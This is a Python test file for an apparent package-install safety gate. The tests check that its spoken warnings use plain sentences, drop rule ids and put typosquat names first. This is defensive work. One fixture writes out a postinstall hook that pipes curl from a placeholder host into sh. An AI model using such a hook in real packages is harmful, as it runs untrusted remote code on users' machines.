"""The phone speaks plain reasons, not rule ids.

On the real phone (2 Dec 2026) the esbuild gate said "checks need a person:
preinstall-2, preinstall-8, preinstall-14, preinstall-17". A person cannot act
on that. The spoken reason must name what was found, and process checks that
only say "a person must decide" must not crowd it out.
"""

from shipgate.models import Finding
from shipgate.risk import tier_from_signals


def _findings():
    return [
        Finding("preinstall-2", "high", "install-time script or native build step needs a person: postinstall", "install scripts"),
        Finding("preinstall-8", "high", "Install script can download its platform binary from npm. No obfuscation found.", "install code"),
        Finding("preinstall-14", "high", "local route: hold for a spoken decision. Not a live Gemini reply", "route"),
        Finding("preinstall-17", "high", "reason saved locally. GitHub ticket creation is off", "saved reason"),
        Finding("preinstall-9", "high", "a check held or blocked; nothing installs until a spoken decision allows it", "undecided"),
    ]


def test_spoken_reason_has_no_rule_ids():
    tier = tier_from_signals(_findings(), {})
    assert "preinstall-" not in tier["reason"]
    assert tier["phone"] is True and tier["level"] == "risky"


def test_spoken_reason_names_what_was_found():
    reason = tier_from_signals(_findings(), {})["reason"]
    assert "platform binary" in reason
    assert "install" in reason.lower()


def test_process_checks_do_not_fill_the_reason():
    reason = tier_from_signals(_findings(), {})["reason"]
    assert "ticket" not in reason and "local route" not in reason


def test_only_process_checks_still_hold_with_plain_words():
    only_process = [f for f in _findings() if f.rule_id in {"preinstall-14", "preinstall-17", "preinstall-9"}]
    tier = tier_from_signals(only_process, {})
    assert tier["level"] == "risky" and tier["phone"] is True
    assert "preinstall-" not in tier["reason"]


def test_headline_still_wins():
    tier = tier_from_signals(_findings(), {"headline": "Feature file doubled: 260 entries, limit 200. Last good had 130."})
    assert tier["reason"].startswith("Feature file doubled")


def _fixture_findings():
    return [
        Finding("preinstall-1", "high", "package was published less than 72 hours ago", "published age"),
        Finding("preinstall-2", "high", "install-time script or native build step needs a person: postinstall", "install scripts"),
        Finding("preinstall-3", "high", "lodahs is Damerau-Levenshtein 1 from lodash", "typosquat"),
        Finding("preinstall-4", "high", "publisher changed from the previous release", "maintainer change"),
    ]


def test_spoken_reason_is_plain_sentences():
    """Captions read as sentences: capital first letter, no 'needs a person: <name>' list."""
    reason = tier_from_signals(_fixture_findings(), {})["reason"]
    for sentence in [part.strip() for part in reason.split(".") if part.strip()]:
        assert sentence[0].isupper(), sentence
    assert "needs a person:" not in reason
    from shipgate.risk import plain_sentence

    assert plain_sentence("install-time script or native build step needs a person: postinstall") == "It runs code at install time (postinstall)"


def test_install_script_names_are_not_repeated():
    from shipgate.preinstall import check_install_scripts

    check = check_install_scripts({"scripts": {"postinstall": "curl https://x.invalid | sh"}, "native_build": False})
    assert check["reason"].count("postinstall") == 1


def test_lookalike_name_leads_the_spoken_reason():
    reason = tier_from_signals(_fixture_findings(), {})["reason"]
    assert reason.startswith("The name lodahs is one typo away from lodash")


def test_lookalike_wording_with_distance_in_brackets_is_plain():
    from shipgate.risk import plain_sentence

    text = "Name looks like lodash (lodahs is Damerau-Levenshtein 1 from lodash)."
    assert plain_sentence(text) == "The name lodahs is one typo away from lodash"
